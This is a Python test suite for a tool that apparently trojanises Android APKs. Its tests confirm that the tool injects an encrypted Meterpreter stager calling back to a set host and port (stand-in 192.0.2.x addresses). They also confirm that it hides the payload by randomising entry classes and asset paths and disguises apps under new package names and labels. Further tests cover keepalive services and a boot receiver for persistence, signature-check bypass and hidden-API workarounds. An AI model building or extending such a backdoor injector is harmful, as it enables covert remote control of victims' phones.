#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""
端到端自测：5 种典型 APK \u00d7 3 种模式 = 15 组。

    python tests/test_e2e.py              # 全跑
    python tests/test_e2e.py base noapp   # 只跑指定形态

每个形态现场用 smali.jar 编 dex、用 xml2axml 编二进制清单，再交给 main.py 处理，
最后用 ApkVerifier 校验产物（对齐 / dex 布局 / 清单改动 / 签名 / 版本矩阵）。
不需要真实 App，也不需要 Android SDK。临时文件写到 tests/_build（已 gitignore）。
"""
import json
import os
import shutil
import subprocess
import sys
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
PROJ = os.path.dirname(HERE)
BUILD = os.path.join(HERE, '_build')
JAR = os.path.join(PROJ, 'libs', 'jar')
JAVA = 'java'
PY = sys.executable

sys.path.insert(0, PROJ)

from utils import MsfConfig  # noqa: E402  (2.0 payload 配置自检)

APP_SMALI = '''.class public Lcom/example/demo/DemoApp;
.super Landroid/app/Application;
.source "DemoApp.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method public onCreate()V
    .locals 2
    invoke-super {p0}, Landroid/app/Application;->onCreate()V
    const-string v0, "DemoApp"
    const-string v1, "onCreate"
    invoke-static {v0, v1}, Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I
    return-void
.end method
'''

ACTIVITY_SMALI = '''.class public Lcom/example/demo/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V
    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .locals 1
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V
    return-void
.end method
'''

EXTRA_SMALI = '''.class public Lcom/example/demo/extra/Extra;
.super Ljava/lang/Object;
.source "Extra.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static hello()Ljava/lang/String;
    .locals 1
    const-string v0, "extra dex"
    return-object v0
.end method
'''

MANIFEST = '''<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.example.demo" android:versionName="1.0" android:versionCode="1">
  <uses-sdk android:minSdkVersion="{min_sdk}" android:targetSdkVersion="{target_sdk}"/>
  <uses-permission android:name="android.permission.INTERNET"/>
  <application{app_name} android:label="Demo"{extra_app}>
    <activity android:name=".MainActivity">
      <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
      </intent-filter>
    </activity>
    <service android:name=".CleanService">
      <intent-filter>
        <action android:name="com.example.demo.PING"/>
      </intent-filter>
    </service>
    <receiver android:name=".BootReceiver"/>
  </application>
</manifest>
'''

SERVICE_SMALI = '''.class public Lcom/example/demo/CleanService;
.super Landroid/app/Service;
.source "CleanService.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Service;-><init>()V
    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method
'''

RECEIVER_SMALI = '''.class public Lcom/example/demo/BootReceiver;
.super Landroid/content/BroadcastReceiver;
.source "BootReceiver.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V
    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .locals 0
    return-void
.end method
'''

VARIANTS = {
    'base':     dict(app_name=True,  lib=True,  target_sdk=33, min_sdk=21, multidex=False),
    'noapp':    dict(app_name=False, lib=True,  target_sdk=33, min_sdk=21, multidex=False),
    'multidex': dict(app_name=True,  lib=False, target_sdk=34, min_sdk=23, multidex=True),
    'nolib':    dict(app_name=True,  lib=False, target_sdk=30, min_sdk=21, multidex=False),
    'oldsdk':   dict(app_name=False, lib=False, target_sdk=22, min_sdk=19, multidex=False),
}

EXPECT = {
    'base':     {'kind': 'application', 'target_sdk': 33},
    'noapp':    {'kind': 'activity',    'target_sdk': 33},
    'multidex': {'kind': 'application', 'target_sdk': 34},
    'nolib':    {'kind': 'application', 'target_sdk': 30},
    'oldsdk':   {'kind': 'activity',    'target_sdk': 24},
}

# 每个形态都跑这些模式；5 = 零改 dex 注入（provider）、6 = 零改 dex + 加密 payload
MODES = (1, 2, 3, 5, 6)

# 壳的固定入口类；--stealth 后清单里不该再出现它
Features_SHELL = 'com.sakuqi.steady.SteadyApplication'


def run(cmd, cwd=None):
    proc = subprocess.run(cmd, cwd=cwd, stdout=subprocess.PIPE,
                          stderr=subprocess.STDOUT)
    if proc.returncode != 0:
        raise RuntimeError('command failed: %s\n%s' % (
            cmd, proc.stdout.decode('utf-8', 'replace')[-3000:]))
    return proc.stdout.decode('utf-8', 'replace')


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w', encoding='utf-8', newline='\n') as fp:
        fp.write(text)


def build_variant(name, cfg):
    """生成 <name>.apk。"""
    out = os.path.join(BUILD, name)
    if os.path.isdir(out):
        shutil.rmtree(out)
    smali = os.path.join(out, 'smali')
    apkroot = os.path.join(out, 'apkroot')
    os.makedirs(apkroot, exist_ok=True)

    write(os.path.join(smali, 'com/example/demo/MainActivity.smali'), ACTIVITY_SMALI)
    write(os.path.join(smali, 'com/example/demo/CleanService.smali'), SERVICE_SMALI)
    write(os.path.join(smali, 'com/example/demo/BootReceiver.smali'), RECEIVER_SMALI)
    if cfg['app_name']:
        write(os.path.join(smali, 'com/example/demo/DemoApp.smali'), APP_SMALI)

    dex = os.path.join(apkroot, 'classes.dex')
    run([JAVA, '-jar', os.path.join(JAR, 'smali.jar'), 'a', smali, '-o', dex])

    if cfg['multidex']:
        smali2 = os.path.join(out, 'smali2')
        write(os.path.join(smali2, 'com/example/demo/extra/Extra.smali'), EXTRA_SMALI)
        run([JAVA, '-jar', os.path.join(JAR, 'smali.jar'), 'a', smali2,
             '-o', os.path.join(apkroot, 'classes2.dex')])

    app_name = ' android:name=".DemoApp"' if cfg['app_name'] else ''
    extra_app = ''
    if cfg['app_name']:
        extra_app = ' android:extractNativeLibs="false"'
    xml = MANIFEST.format(min_sdk=cfg['min_sdk'], target_sdk=cfg['target_sdk'],
                          app_name=app_name, extra_app=extra_app)
    xmlpath = os.path.join(out, 'AndroidManifest.xml')
    write(xmlpath, xml)
    run([JAVA, '-jar', os.path.join(JAR, 'xml2axml.jar'), 'e', xmlpath,
         os.path.join(apkroot, 'AndroidManifest.xml')])

    with open(os.path.join(apkroot, 'resources.arsc'), 'wb') as fp:
        fp.write(b'FAKE_ARSC' + b'\x00' * 1016)
    write(os.path.join(apkroot, 'res/values/strings.xml'), '\x00' * 32)

    if cfg['lib']:
        abi = os.path.join(apkroot, 'lib', 'arm64-v8a')
        os.makedirs(abi, exist_ok=True)
        so_src = os.path.join(PROJ, 'libs', 'ShellDexDir', 'jni_lib',
                          'arm64-v8a', 'libsteady-lib.so')
        shutil.copyfile(so_src, os.path.join(abi, 'libdummy.so'))

    from utils.ApkZipper import ApkZipper
    apk = os.path.join(BUILD, name + '.apk')
    ApkZipper(apkroot, apk).Build()
    return apk


def run_main(apk, mode, extra=()):
    """跑 main.py；返回 (rc, output)。"""
    args = [PY, 'main.py', '-n', apk, '-m', str(mode)]
    if mode in (1, 2, 5, 6):
        args += ['--lhost', '192.0.2.00', '--lport', '4444']
    args += list(extra)
    if mode == 6:
        # 夹具 minSdk=21，2.0 起模式 6 会自动降级为明文 payload；
        # 这里显式抬到 26，保证常规用例真的覆盖 InMemoryDexClassLoader + 加密分支。
        args += ['--min-sdk', '26']
    proc = subprocess.run(args, cwd=PROJ, stdout=subprocess.PIPE,
                          stderr=subprocess.STDOUT)
    return proc.returncode, proc.stdout.decode('utf-8', 'replace')


def dex_sha(apkpath):
    """返回 {dex 名: sha256}。"""
    import hashlib
    import zipfile
    with zipfile.ZipFile(apkpath) as zf:
        return {n: hashlib.sha256(zf.read(n)).hexdigest()
                for n in zf.namelist() if n.endswith('.dex')}


def check_output(apk, tmpdir):
    from utils.ApkVerifier import Verify
    from utils.ManifestTools import ReadInfo
    from utils.ApkZipper import safe_extract
    safe_extract(apk, tmpdir)
    return Verify(apk), ReadInfo(os.path.join(tmpdir, 'AndroidManifest.xml'))


def report_of():
    with open(os.path.join(PROJ, 'WorkDir', 'report.json'), encoding='utf-8') as fp:
        return json.load(fp)



def have_device():
    """有真机接入时，--doctor 的验收口径从「no-device」换成「给出诊断结论」。"""
    try:
        out = subprocess.run(['adb', 'devices'], capture_output=True,
                             text=True, encoding='utf-8',
                             errors='replace', timeout=20).stdout
    except Exception:  # noqa: BLE001
        return False
    for line in (out or '').splitlines()[1:]:
        if line.strip().endswith('device'):
            return True
    return False


def run_main_args(apk, extra, timeout=900):
    """跑 main.py 并追加任意参数；返回 (rc, output)。"""
    args = [PY, 'main.py', '-n', apk] + list(extra)
    proc = subprocess.run(args, cwd=PROJ, stdout=subprocess.PIPE,
                          stderr=subprocess.STDOUT, timeout=timeout)
    return proc.returncode, proc.stdout.decode('utf-8', 'replace')


def extra_cases(failures, apk):
    """2.0 新功能：模式 4 / --analyze / --dry-run / 马甲包 / --jobs 1 / --log。"""
    total = 0

    def record(tag, problems):
        nonlocal total
        total += 1
        if problems:
            failures.append(f'{tag}: ' + '; '.join(problems))
            print(f'  {tag}: FAIL ' + '; '.join(problems))
        else:
            print(f'  {tag}: PASS')

    # 1) 模式 4：只整备（不换壳、不改 dex、修 4KB so 并对齐）
    m4 = os.path.join(BUILD, 'extra_m4.apk')
    rc, out = run_main_args(apk, ['-m', '4', '-o', m4])
    problems = [] if rc == 0 else [f'exit={rc} ' + out.strip().splitlines()[-1]]
    if not problems:
        tmpdir = os.path.join(BUILD, 'extra_m4')
        shutil.rmtree(tmpdir, ignore_errors=True)
        os.makedirs(tmpdir, exist_ok=True)
        verify, info = check_output(m4, tmpdir)
        problems += list(verify['problems'])
        if verify['manifest']['application'] != 'com.example.demo.DemoApp':
            problems.append(f"mode4 不应换壳，实际 {verify['manifest']['application']}")
        if len(verify['dexes']) != 1:
            problems.append(f"mode4 不应改 dex，实际 {len(verify['dexes'])} 个")
        if not all(e['ok'] for e in verify['elfs']):
            problems.append('mode4 应把自带 so 修成 16KB 对齐')
        if verify['manifest']['permission_count'] > 3:
            problems.append('mode4 不应批量加权限')
    record('extra/mode4', problems)

    # 2) --analyze：未签名输入应报问题（rc=2），签名产物应全绿（rc=0）
    rc, out = run_main_args(apk, ['--analyze'])
    problems = []
    if rc != 2:
        problems.append(f'未签名输入 --analyze 应 exit=2，实际 {rc}')
    if '未签名' not in out and 'apksigner verify 未通过' not in out:
        problems.append('--analyze 未报告签名问题')
    record('extra/analyze-unsigned', problems)

    rc, out = run_main_args(m4, ['--analyze'])
    record('extra/analyze-signed', [] if rc == 0 else [f'exit={rc}'])

    # 3) --dry-run：不生成 APK
    before = set(os.listdir(BUILD))
    rc, out = run_main_args(apk, ['-m', '1', '--lhost', '192.0.2.00', '--lport', '4444',
                                  '--dry-run'])
    problems = []
    if rc != 0:
        problems.append(f'exit={rc}')
    if '执行计划' not in out:
        problems.append('--dry-run 未打印计划')
    after = set(os.listdir(BUILD))
    created = {n for n in after - before if n.endswith('.apk')}
    if created:
        problems.append(f'--dry-run 不该生成 APK: {created}')
    record('extra/dry-run', problems)

    # 4) 马甲包 + 单线程 + 日志
    stealth = os.path.join(BUILD, 'extra_stealth.apk')
    logpath = os.path.join(BUILD, 'extra_stealth.log')
    rc, out = run_main_args(apk, [
        '-m', '1', '--lhost', '192.0.2.00', '--lport', '4444',
        '--rename-package', 'com.example.renamed', '--label', '测试应用',
        '--jobs', '1', '--log', logpath, '-o', stealth])
    problems = [] if rc == 0 else [f'exit={rc} ' + out.strip().splitlines()[-1]]
    if not problems:
        tmpdir = os.path.join(BUILD, 'extra_stealth')
        shutil.rmtree(tmpdir, ignore_errors=True)
        os.makedirs(tmpdir, exist_ok=True)
        verify, info = check_output(stealth, tmpdir)
        problems += list(verify['problems'])
        if verify['manifest']['package'] != 'com.example.renamed':
            problems.append(f"包名未改: {verify['manifest']['package']}")
        if info.get('label') != '测试应用':
            problems.append(f"显示名未改: {info.get('label')}")
        if verify['manifest']['launcher_activity'] != 'com.example.demo.MainActivity':
            problems.append('启动 Activity 应被补全成旧包名绝对名，'
                            f"实际 {verify['manifest']['launcher_activity']}")
        rep = report_of()
        if rep.get('shell_application') != 'com.example.demo.DemoApp':
            problems.append('壳 meta-data app_name 应为原 Application')
        if rep.get('jobs') != 1:
            problems.append(f"jobs 应为 1，实际 {rep.get('jobs')}")
        if not (os.path.isfile(logpath) and os.path.getsize(logpath) > 200):
            problems.append('--log 未写出日志')
    record('extra/stealth-package', problems)

    # 5) --quiet：只剩成功/错误行
    rc, out = run_main_args(apk, ['-m', '3', '--quiet', '-o', os.path.join(BUILD, 'extra_q.apk')])
    problems = []
    if rc != 0:
        problems.append(f'exit={rc}')
    if 'mode 3' in out and '[+] 产物' not in out:
        problems.append('--quiet 应保留成功行')
    record('extra/quiet', problems)

    # 5.5) 模式 5 + 马甲包：provider 必须落在新包名下、宿主 dex 不变
    m5s = os.path.join(BUILD, 'extra_m5_stealth.apk')
    rc, out = run_main_args(apk, [
        '-m', '5', '--lhost', '192.0.2.00', '--lport', '4444',
        '--rename-package', 'com.example.m5', '--label', '零改注入',
        '-o', m5s])
    problems = [] if rc == 0 else [f'exit={rc} ' + out.strip().splitlines()[-1]]
    if not problems:
        tmpdir = os.path.join(BUILD, 'extra_m5_stealth')
        shutil.rmtree(tmpdir, ignore_errors=True)
        os.makedirs(tmpdir, exist_ok=True)
        verify, info = check_output(m5s, tmpdir)
        problems += list(verify['problems'])
        if verify['manifest']['package'] != 'com.example.m5':
            problems.append(f"包名未改: {verify['manifest']['package']}")
        if info.get('label') != '零改注入':
            problems.append(f"显示名未改: {info.get('label')}")
        if verify['manifest']['application'] != 'com.example.demo.DemoApp':
            problems.append(f"mode5 不应换壳，实际 {verify['manifest']['application']}")
        provs = [c for c in info['components'] if c['tag'] == 'provider']
        if not provs:
            problems.append('mode5 未声明 provider')
        elif not provs[0]['name'].startswith('com.'):
            problems.append(f"provider 全限定名异常: {provs[0]['name']}")
        src_sha = dex_sha(apk)
        out_sha = dex_sha(m5s)
        for name_, h in src_sha.items():
            if out_sha.get(name_) != h:
                problems.append(f'mode5 马甲包改动了宿主 dex {name_}')
    record('extra/mode5-stealth', problems)

    # 6) install.py --check：体检入口能跑通，且不写任何文件
    envfile = os.path.join(PROJ, 'tools', 'env.sh')
    stat_before = os.path.getmtime(envfile) if os.path.isfile(envfile) else None
    proc = subprocess.run([PY, 'install.py', '--check'], cwd=PROJ,
                          stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=600)
    out = proc.stdout.decode('utf-8', 'replace')
    problems = []
    if proc.returncode not in (0, 1):
        problems.append(f'install.py --check 异常退出 exit={proc.returncode}')
    for needle in ('Python', 'Java', 'libs/jar/baksmali.jar'):
        if needle not in out:
            # 把体检脚本的实际输出带上，CI 上出问题才不用靠猜
            tail = ' | '.join(x.strip() for x in out.splitlines()[-6:])[:400]
            problems.append(f'体检输出缺 {needle}（exit={proc.returncode} 尾部：{tail}）')
    if proc.returncode == 0 and '== 结果汇总 ==' in out:
        problems.append('--check 通过时不应进入安装流程（不该出现结果汇总）')
    if stat_before is not None and os.path.isfile(envfile) \
            and os.path.getmtime(envfile) != stat_before:
        problems.append('--check 不应改写 tools/env.sh')
    record('extra/install-check', problems)

    # 7) 大小写冲突条目：Windows 上解包会把 res/-B.png 与 res/-b.png 合并，
    #    重打包后条目丢失 → App 一启动就崩（真实事故）。这里造一个只差大小写
    #    的 APK，验证「解包→重打包」条目数与 CRC 都不变。
    import zipfile as _zf
    col_apk = os.path.join(BUILD, 'extra_casecollide.apk')
    with zipfile.ZipFile(apk) as src, zipfile.ZipFile(col_apk, 'w', _zf.ZIP_DEFLATED) as dst:
        for item in src.infolist():
            if item.filename.startswith('META-INF/'):
                continue
            dst.writestr(item, src.read(item.filename))
        for n in ('res/x/B.png', 'res/x/b.png', 'res/x/B.PNG'):
            dst.writestr(n, b'payload-' + n.encode())
    from utils.ApkZipper import ApkZipper, safe_extract
    col_dir = os.path.join(BUILD, 'extra_casecollide_dir')
    shutil.rmtree(col_dir, ignore_errors=True)
    os.makedirs(col_dir, exist_ok=True)
    ex = safe_extract(col_apk, col_dir)
    col_out = os.path.join(BUILD, 'extra_casecollide_out.apk')
    ApkZipper(col_dir, col_out).Build()
    with zipfile.ZipFile(col_apk) as a, zipfile.ZipFile(col_out) as b:
        na = {i.filename: i.CRC for i in a.infolist()}
        nb = {i.filename: i.CRC for i in b.infolist()}
    problems = []
    if ex['collisions'] != 2:
        problems.append(f'应检出 2 个大小写冲突，实际 {ex["collisions"]}')
    missing = sorted(set(na) - set(nb))
    diff = sorted(n for n in set(na) & set(nb) if na[n] != nb[n])
    if missing:
        problems.append(f'重打包丢条目: {missing[:5]}')
    if diff:
        problems.append(f'重打包内容串位: {diff[:5]}')
    record('extra/case-collision', problems)

    # 9) 2.0：--mode-help 必须能把六种模式都讲清楚
    rc, out = run_main_args(apk, ['--mode-help'])
    problems = []
    if rc != 0:
        problems.append(f'--mode-help 退出码 {rc}')
    for token in ('模式 1', '模式 6', 'InMemoryDexClassLoader', '怎么选'
                  , '适用机型', '什么时候用'):
        if token not in out:
            problems.append(f'--mode-help 输出缺少「{token}」')
    record('extra/mode-help', problems)

    # 10) 3.0：目标 minSdk < 26 时，模式 6 改用磁盘 dex 加载，payload 仍然加密
    low = os.path.join(BUILD, 'extra_low26.apk')
    rc, out = run_main_args(apk, [
        '-m', '6', '--lhost', '192.0.2.00', '--lport', '4444', '--jobs', '2',
        '-o', low])
    problems = []
    if rc != 0:
        problems.append(f'低 minSdk 模式 6 应降级成功，退出码 {rc}')
    if '自动降级' not in out:
        problems.append('没有提示自动降级')
    rp = os.path.join(PROJ, 'WorkDir', 'report.json')
    if os.path.isfile(rp):
        import json as _json
        rep = _json.load(open(rp, encoding='utf-8'))
        if rep.get('payload_encrypted_fallback'):
            problems.append('3.0 不应再退回明文 payload')
        inject = rep.get('inject') or {}
        if inject.get('strategy') != 'assets-encrypted-payload':
            problems.append(f"模式 6 加密注入 strategy 应为 assets-encrypted-payload，"
                            f"实际 {inject.get('strategy')}")
        if inject.get('payload_encrypted') is not True:
            problems.append('payload 应保持加密')
        if inject.get('loader_strategy') != 'disk':
            problems.append(f"loader_strategy 应为 disk，实际 {inject.get('loader_strategy')}")
    if os.path.isfile(low):
        with zipfile.ZipFile(low) as z:
            names = z.namelist()
            if 'assets/apkhook/payload.bin' not in names:
                problems.append('低版本包也应带加密 payload.bin')
            if any(n.startswith('assets/apkhook/dex/') for n in names):
                problems.append('模式 6 不该改动宿主 dex 布局')
    else:
        problems.append('降级后没有产物')
    record('extra/compat-fallback', problems)

    # 11) 2.0：--strict-compat 时不降级，直接报错退出
    rc, out = run_main_args(apk, [
        '-m', '6', '--lhost', '192.0.2.00', '--lport', '4444', '--strict-compat'])
    problems = []
    if rc == 0:
        problems.append('--strict-compat 应该失败退出')
    if 'InMemoryDexClassLoader' not in out:
        problems.append('报错信息应说明 InMemoryDexClassLoader 不可用')
    if '自动降级' in out:
        problems.append('严格模式下不该提示自动降级')
    record('extra/compat-strict', problems)

    # 12) 2.0：内置 stager 必须带「Android 14+ 动态加载只读」补丁
    rc, out = run_main_args(apk, [
        '-m', '5', '--lhost', '192.0.2.00', '--lport', '4444', '--jobs', '2',
        '-o', os.path.join(BUILD, 'extra_stager.apk')])
    problems = []
    if rc != 0:
        problems.append(f'模式 5 打包失败，退出码 {rc}')
    payload = os.path.join(PROJ, 'WorkDir', 'dexfile', 'built', 'payload.dex')
    if not os.path.isfile(payload):
        problems.append('没有生成 payload.dex')
    else:
        blob = open(payload, 'rb').read().decode('latin-1')
        for token in ('setReadOnly', 'stage saved read-only',
                      'stage load or exec failed'):
            if token not in blob:
                problems.append(f'payload.dex 缺少 stager 补丁标记「{token}」')
    record('extra/stager-patched', problems)

    # 13) 2.0：payload 配置必须是 TLV（现代 meterpreter 用
    #     ConfigParser/TLVPacket 解析；定长旧格式会抛 NegativeArraySizeException，
    #     表现为「Meterpreter session N is not valid and will be closed / Died」）
    problems = []
    rc, out = run_main_args(apk, [
        '-m', '6', '--min-sdk', '26', '--lhost', '192.0.2.01', '--lport', '5555',
        '--jobs', '2', '-o', os.path.join(BUILD, 'extra_tlv.apk')])
    if rc != 0:
        problems.append(f'模式 6 打包失败，退出码 {rc}')
    payload = os.path.join(PROJ, 'WorkDir', 'dexfile', 'built', 'payload.dex')
    if not os.path.isfile(payload):
        problems.append('没有生成 payload.dex')
    else:
        blob = open(payload, 'rb').read()
        info = None
        # 配置块在 dex 里的偏移会随 smali 往返变化，逐个偏移试解析
        for off in range(0, max(0, len(blob) - MsfConfig.CONFIG_BLOCK_SIZE) + 1):
            try:
                info = MsfConfig.verify_config_block(
                    blob[off:off + MsfConfig.CONFIG_BLOCK_SIZE], '192.0.2.01', 5555)
            except Exception:
                continue
            break
        if not info:
            problems.append('payload.dex 里找不到合法的 TLV 配置块')
        else:
            if info['packet_type'] != MsfConfig.PACKET_TYPE_CONFIG:
                problems.append(f"packet 类型不是 CONFIG：{info['packet_type']}")
            if info['uuid_len'] != 16 or info['session_guid_len'] != 16:
                problems.append('UUID/SESSION_GUID 长度不是 16')
            if not info['c2']:
                problems.append('没有 C2 传输组')
            elif 'tcp://192.0.2.01:5555' not in info['c2'][0]['url']:
                problems.append(f"C2 URL 不对：{info['c2'][0]['url']}")
    # 旧格式必须被拒绝（回归保护：别又改回定长布局）
    legacy = (bytes(48) + b'tcp://192.0.2.01:5555'.ljust(512, b'\x00')
              + b'\x00\x00\x01\x2c' + b'\x00\x00\x0e\x10' + b'\x00\x00\x00\x0a'
              + bytes(6) + b'\xff\xff\xff\xff')
    legacy = legacy + bytes(MsfConfig.CONFIG_BLOCK_SIZE - len(legacy))
    try:
        MsfConfig.verify_config_block(legacy)
    except MsfConfig.MsfConfigError:
        pass
    else:
        problems.append('旧定长配置竟然也解析通过，校验逻辑失效了')
    record('extra/msf-config-tlv', problems)
    # extra/stager-config-url: stager reads connect url from block offset 0x1000
    rc, output = run_main_args(apk, ['-m', '6', '--min-sdk', '26',
                                     '--lhost', '192.0.2.02', '--lport', '4444',
                                     '--jobs', '2',
                                     '-o', os.path.join('BUILD', 'extra_stager_url.apk')])
    problems = []
    if rc != 0:
        problems.append('main.py exit=%d' % rc)
    else:
        blob = open(os.path.join(PROJ, 'WorkDir', 'dexfile', 'built', 'payload.dex'), 'rb').read()
        want = b'tcp://192.0.2.02:4444'
        hit = False
        for off in range(0, max(0, len(blob) - MsfConfig.CONFIG_BLOCK_SIZE) + 1):
            p = off + MsfConfig.URL_OFFSET
            if blob[p:p + len(want)] == want:
                hit = True
                break
        if not hit:
            problems.append('no ascii url at offset 0x1000 in config block')
    record('extra/stager-config-url', problems)
    # extra/keepalive-service: provider modes must ship a foreground keep-alive
    # service + the matching permissions, otherwise Android freezes the app
    # when it goes to background and the payload socket dies.
    rc, output = run_main_args(apk, ['-m', '6', '--min-sdk', '26',
                                     '--lhost', '192.0.2.03', '--lport', '4444',
                                     '--jobs', '2',
                                     '-o', os.path.join('BUILD', 'extra_keepalive.apk')])
    problems = []
    if rc != 0:
        problems.append('main.py exit=%d' % rc)
    else:
        rep = json.load(open(os.path.join(PROJ, 'WorkDir', 'report.json'),
                             encoding='utf-8'))
        keep = rep.get('keepalive_service')
        if not keep:
            problems.append('report 里没有 keepalive_service')
        svc = (rep.get('manifest_patch') or {}).get('service') or {}
        if not svc:
            problems.append('manifest 里没写 service')
        elif svc.get('foreground_service_type') != 1:
            problems.append('foreground_service_type=%r' % svc.get('foreground_service_type'))
        elif keep and svc.get('name') != keep:
            problems.append('service name 与 report 不一致')
        added = set((rep.get('manifest_patch') or {}).get('permissions_added') or [])
        for perm in ('android.permission.FOREGROUND_SERVICE',
                     'android.permission.FOREGROUND_SERVICE_DATA_SYNC',
                     'android.permission.WAKE_LOCK'):
            if perm not in added:
                problems.append('少了权限 %s' % perm)
    record('extra/keepalive-service', problems)
    return total


def v3_cases(failures, apk):
    """3.0 新能力：--stealth / --keepalive full / --hiddenapi / --sig-bypass /
    --cert-profile / --split / --json / --doctor。"""
    total = 0

    def record(tag, problems):
        nonlocal total
        total += 1
        if problems:
            failures.append(f'{tag}: ' + '; '.join(problems))
            print(f'  {tag}: FAIL ' + '; '.join(problems))
        else:
            print(f'  {tag}: PASS')

    def report():
        path = os.path.join(PROJ, 'WorkDir', 'report.json')
        if not os.path.isfile(path):
            return {}
        with open(path, encoding='utf-8') as fp:
            return json.load(fp)

    def build(tag, extra, name):
        out_apk = os.path.join(BUILD, name)
        rc, out = run_main_args(apk, extra + ['-o', out_apk])
        return rc, out, out_apk

    # 1) --stealth：入口类、资源目录、日志名全部随机，且不再带 debuggable
    rc, out, apk1 = build('v3/stealth', [
        '-m', '6', '--lhost', '192.0.2.1', '--lport', '4444',
        '--stealth', '--seed', '7'], 'v3_stealth.apk')
    problems = [] if rc == 0 else [f'exit={rc} ' + (out.strip().splitlines() or [''])[-1]]
    if not problems:
        rep = report()
        plan = rep.get('stealth') or {}
        entry = plan.get('entry_class') or ''
        if (rep.get('features') or {}).get('stealth') is not True:
            problems.append('report.features.stealth 应为 true')
        if not entry or entry == Features_SHELL:
            problems.append(f'入口类未随机化: {entry!r}')
        elif 'sakuqi' in entry:
            problems.append(f'入口类仍带固定包名: {entry}')
        if plan.get('assets') in (None, '', 'apkhook'):
            problems.append(f"资源目录未随机化: {plan.get('assets')!r}")
        with zipfile.ZipFile(apk1) as z:
            names = z.namelist()
            if any(n.startswith('assets/apkhook/') for n in names):
                problems.append('--stealth 后仍用 assets/apkhook/')
            if not any(n.startswith(f"assets/{plan.get('assets')}/") for n in names):
                problems.append('随机资源目录里没有 payload')
        tmp = os.path.join(BUILD, 'v3_stealth_out')
        shutil.rmtree(tmp, ignore_errors=True)
        os.makedirs(tmp, exist_ok=True)
        verify, info = check_output(apk1, tmp)
        if verify['manifest']['application'] == Features_SHELL:
            problems.append('--stealth 后清单入口仍是固定壳类')
        if info.get('debuggable') is True:
            problems.append('--stealth 后不应带 debuggable')
    record('v3/stealth', problems)

    # 2) --keepalive full：主服务 + 看门狗 + JobService + 开机广播
    rc, out, apk2 = build('v3/keepalive', [
        '-m', '6', '--lhost', '192.0.2.1', '--lport', '4444',
        '--keepalive', 'full'], 'v3_keepalive.apk')
    problems = [] if rc == 0 else [f'exit={rc}']
    if not problems:
        rep = report()
        ka = rep.get('keepalive') or {}
        services = ka.get('services') or []
        receivers = ka.get('receivers') or []
        if ka.get('level') != 'full':
            problems.append(f"level 应为 full，实际 {ka.get('level')}")
        if len(services) < 3:
            problems.append(f'full 至少要有 3 个 service，实际 {services}')
        if not receivers:
            problems.append('full 应带开机广播 receiver')
        tmp = os.path.join(BUILD, 'v3_keepalive_out')
        shutil.rmtree(tmp, ignore_errors=True)
        os.makedirs(tmp, exist_ok=True)
        verify, info = check_output(apk2, tmp)
        if 'android.permission.RECEIVE_BOOT_COMPLETED' not in info['permissions']:
            problems.append('缺 RECEIVE_BOOT_COMPLETED 权限')
        comp = [c['name'] for c in info['components'] if c['tag'] == 'service']
        for name_ in services:
            if not any(c.endswith(name_.split('.')[-1]) for c in comp):
                problems.append(f'清单里没有 service {name_}')
    record('v3/keepalive-full', problems)

    # 3) --hiddenapi：unsafe 只留 direct+unsafe 阶梯；off 时模式 1 必须拒跑
    rc, out, _apk = build('v3/hiddenapi', [
        '-m', '1', '--lhost', '192.0.2.1', '--lport', '4444',
        '--hiddenapi', 'unsafe'], 'v3_hiddenapi.apk')
    problems = [] if rc == 0 else [f'exit={rc}']
    if not problems:
        ha = report().get('hiddenapi') or {}
        if ha.get('choice') != 'unsafe':
            problems.append(f"choice 应为 unsafe，实际 {ha.get('choice')}")
        if ha.get('ladder') != ['direct', 'unsafe']:
            problems.append(f"unsafe 阶梯应只剩 direct/unsafe，实际 {ha.get('ladder')}")
    # 3.0 起模式 1/3 默认明文宿主 dex，关掉豁免本身不再致命；
    # 只有显式 --encrypt-dex（壳必须自己塞 dex 回 ClassLoader）才必须拒绝
    rc_plain, _ = run_main_args(apk, ['-m', '1', '--lhost', '192.0.2.1',
                                      '--lport', '4444', '--hiddenapi', 'off',
                                      '-o', os.path.join(BUILD, 'v3_hiddenapi_plain.apk')])
    if rc_plain != 0:
        problems.append('--hiddenapi off + 明文宿主 dex 不该失败（3.0 默认形态）')
    rc2, out2 = run_main_args(apk, ['-m', '1', '--lhost', '192.0.2.1',
                                    '--lport', '4444', '--hiddenapi', 'off',
                                    '--encrypt-dex'])
    if rc2 == 0:
        problems.append('--hiddenapi off + --encrypt-dex + -m 1 应当直接失败')
    if '隐藏 API' not in out2 and 'hiddenapi' not in out2.lower():
        problems.append('off 的报错应说明隐藏 API 不可用')
    record('v3/hiddenapi', problems)

    # 4) --sig-bypass：生成签名校验改写 + 独立入口类（无校验点时也要如实汇报）
    rc, out, apk4 = build('v3/sigbypass', [
        '-m', '6', '--lhost', '192.0.2.1', '--lport', '4444',
        '--sig-bypass', '--seed', '3'], 'v3_sigbypass.apk')
    problems = [] if rc == 0 else [f'exit={rc} ' + (out.strip().splitlines() or [''])[-1]]
    if not problems:
        rep = report()
        hook = rep.get('sigbypass') or {}
        if hook.get('ok') is not True:
            problems.append(f"sigbypass 未生效: {hook}")
        if not (rep.get('sigscan') or {}).get('ok'):
            problems.append('默认应做过签名校验点扫描')
